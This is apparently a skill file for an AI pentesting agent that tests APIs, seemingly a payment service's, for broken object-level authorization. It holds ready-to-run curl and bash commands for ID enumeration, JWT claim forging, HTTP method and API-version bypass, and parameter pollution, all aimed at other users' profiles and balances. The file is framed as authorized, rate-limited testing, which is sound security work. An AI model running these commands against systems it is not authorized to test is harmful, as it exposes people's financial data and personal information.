---
name: broken-object-level-auth
description: Test for Broken Object Level Authorization (BOLA/IDOR) where API endpoints expose object identifiers allowing unauthorized access to other users' resources.
---

# Broken Object Level Authorization (BOLA)

OWASP API Security Top 10 #1. Test after mapping endpoints that accept user-controlled object identifiers (IDs, UUIDs, phone numbers, account references).

## When to use

Load when any API endpoint accepts a resource identifier that could reference another user's data:

- User profile endpoints with user_id, account_id, esewa_id, phone number parameters
- Transaction history/detail endpoints with transaction_id
- Document/KYC endpoints with document_id, user_id path parameters
- Admin endpoints accessible with regular user tokens
- Any endpoint returning user-specific data where the identifier is predictable or enumerable

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/endpoint"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- `-sS` — silent with errors shown
- `-w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n"` — log status and size
- Maximum rate: 5 requests per second

## Methodology

### 1. Identify Object References
```
Map all endpoints that accept identifiers:
- Path parameters: /api/users/{id}, /api/transactions/{txn_id}
- Query parameters: ?user_id=X, ?account_id=Y
- Header values: esewa_id, device_unique_id
- Body parameters: {"user_id": "X"}
```

### 2. Horizontal Privilege Escalation
```
For each identified endpoint:
1. Authenticate as User A, note the bearer token
2. Identify User A's resource IDs from normal responses
3. Replace resource IDs with User B's IDs (increment, decrement, known values)
4. Send request with User A's token but User B's resource ID
5. Compare: does the response return User B's data?

Evidence pattern (curl):
curl -s -w "\nHTTP_CODE:%{http_code}" \
  -H "Authorization: Bearer <user_a_token>" \
  -H "Content-Type: application/json" \
  "https://target/api/endpoint/<user_b_resource_id>"
```

### 3. Vertical Privilege Escalation
```
For admin endpoints discovered via OpenAPI/documentation:
1. Authenticate as regular user
2. Attempt to access admin-only endpoints with regular bearer token
3. Test with no token at all
4. Test with expired/invalid token

Key admin endpoints to test:
- /api/admin/* routes
- /api/*/admin/* nested routes
- Management/configuration endpoints
- User management endpoints (list all users, modify other users)
```

### 4. Parameter Tampering on Object References
```
Manipulate identifiers systematically:
- Numeric IDs: increment/decrement (id=1001 → id=1002)
- Phone numbers: change digits (9843755767 → 9843755768)
- UUIDs: modify last segment
- Encoded values: decode, modify, re-encode
- Array injection: id[]=1001&id[]=1002
```

### 5. Response Comparison
```
For each test, compare:
- HTTP status codes (200 vs 401/403)
- Response body size differences
- Presence of other user's PII (name, email, phone, balance)
- Error messages that confirm existence vs generic errors
```

## Evidence Requirements

Each finding needs L3 curl evidence:
- Full request with headers (redact only secrets)
- Full response with status code and body
- Clear demonstration that User A's token accessed User B's data
- Timestamp correlation with traffic capture

## Advanced techniques

### BOLA exploitation patterns

```bash
# 1. Sequential ID enumeration
for ID in $(seq 1001 1005); do
  curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
    -o /dev/null -w "ID=$ID → %{http_code} (%{size_download} bytes)\n" \
    -H "Authorization: Bearer ${TOKEN_A}" \
    "https://TARGET/api/users/$ID/profile"
done

# 2. UUID harvesting — extract IDs from other API responses
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -H "Authorization: Bearer ${TOKEN_A}" \
  "https://TARGET/api/transactions" | grep -oP '"user_id"\s*:\s*"[^"]+"'

# 3. GraphQL node() query with global relay IDs
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -X POST -H "Authorization: Bearer ${TOKEN_A}" -H "Content-Type: application/json" \
  -d '{"query":"{ node(id:\"VXNlcjoxMDAy\") { ... on User { id email phone balance } } }"}' \
  "https://TARGET/graphql"

# 4. Array injection — request multiple IDs at once
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -H "Authorization: Bearer ${TOKEN_A}" \
  "https://TARGET/api/users?id[]=1001&id[]=1002&id[]=1003"

# 5. Wildcard/glob in ID fields
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -H "Authorization: Bearer ${TOKEN_A}" \
  "https://TARGET/api/users/*/profile"
```

### JWT payload ID replacement

```bash
# If JWT signature isn't verified, swap user_id claim
# Decode JWT payload (base64)
echo "$JWT" | cut -d. -f2 | base64 -d 2>/dev/null | jq .
# Change user_id, re-encode, keep original signature
HEADER=$(echo "$JWT" | cut -d. -f1)
PAYLOAD=$(echo "$JWT" | cut -d. -f2 | base64 -d | jq '.user_id = "VICTIM_ID"' | base64 -w0 | tr '+/' '-_' | tr -d '=')
SIG=$(echo "$JWT" | cut -d. -f3)
FORGED="${HEADER}.${PAYLOAD}.${SIG}"
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -H "Authorization: Bearer ${FORGED}" \
  "https://TARGET/api/user/profile"
```

### HTTP method tampering for BOLA bypass

```bash
# If GET is blocked, try other methods on same resource
for METHOD in GET POST PUT PATCH DELETE HEAD OPTIONS; do
  curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
    -X $METHOD -o /dev/null -w "$METHOD → %{http_code}\n" \
    -H "Authorization: Bearer ${TOKEN_A}" \
    "https://TARGET/api/users/${VICTIM_ID}/profile"
done

# Method override headers
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -X POST -H "X-HTTP-Method-Override: GET" \
  -H "Authorization: Bearer ${TOKEN_A}" \
  "https://TARGET/api/users/${VICTIM_ID}/profile"
```

### API version bypass for BOLA

```bash
# Older API versions often lack authorization checks
for VER in v1 v0 v2 v3 beta internal; do
  curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
    -o /dev/null -w "/api/$VER/ → %{http_code}\n" \
    -H "Authorization: Bearer ${TOKEN_A}" \
    "https://TARGET/api/$VER/users/${VICTIM_ID}/profile"
done
```

### Parameter pollution and encoding tricks

```bash
# Duplicate parameter — some frameworks take the last value
curl -sS -H "Authorization: Bearer ${TOKEN_A}" \
  "https://TARGET/api/profile?user_id=${OWN_ID}&user_id=${VICTIM_ID}"

# URL-encoded ID
curl -sS -H "Authorization: Bearer ${TOKEN_A}" \
  "https://TARGET/api/users/%31%30%30%32/profile"

# Unicode normalization
curl -sS -H "Authorization: Bearer ${TOKEN_A}" \
  "https://TARGET/api/users/１００２/profile"

# JSON body override when ID is in URL
curl -sS -X POST -H "Authorization: Bearer ${TOKEN_A}" \
  -H "Content-Type: application/json" \
  -d '{"user_id":"VICTIM_ID"}' \
  "https://TARGET/api/users/${OWN_ID}/profile"
```

### Severity assessment

| Access achieved | Impact | Severity |
|---|---|---|
| Read another user's financial data (balance, transactions) | Direct financial data exposure | Critical |
| Write operations on another user's resources | Data integrity compromise | Critical |
| Read another user's PII (name, email, phone, address) | Privacy violation | High |
| Read non-sensitive data of other users | Information disclosure | Medium |
| Confirm existence of other user IDs | User enumeration | Low |
| Access own data via unintended path (no cross-user) | Informational | Info |

## Constraints

- Do not modify or delete other users' data
- Read-only access attempts only
- Do not enumerate large ranges of IDs (test 3-5 adjacent values max)
- Respect rate limits
- Document negative results as facts (endpoint properly enforces authorization)
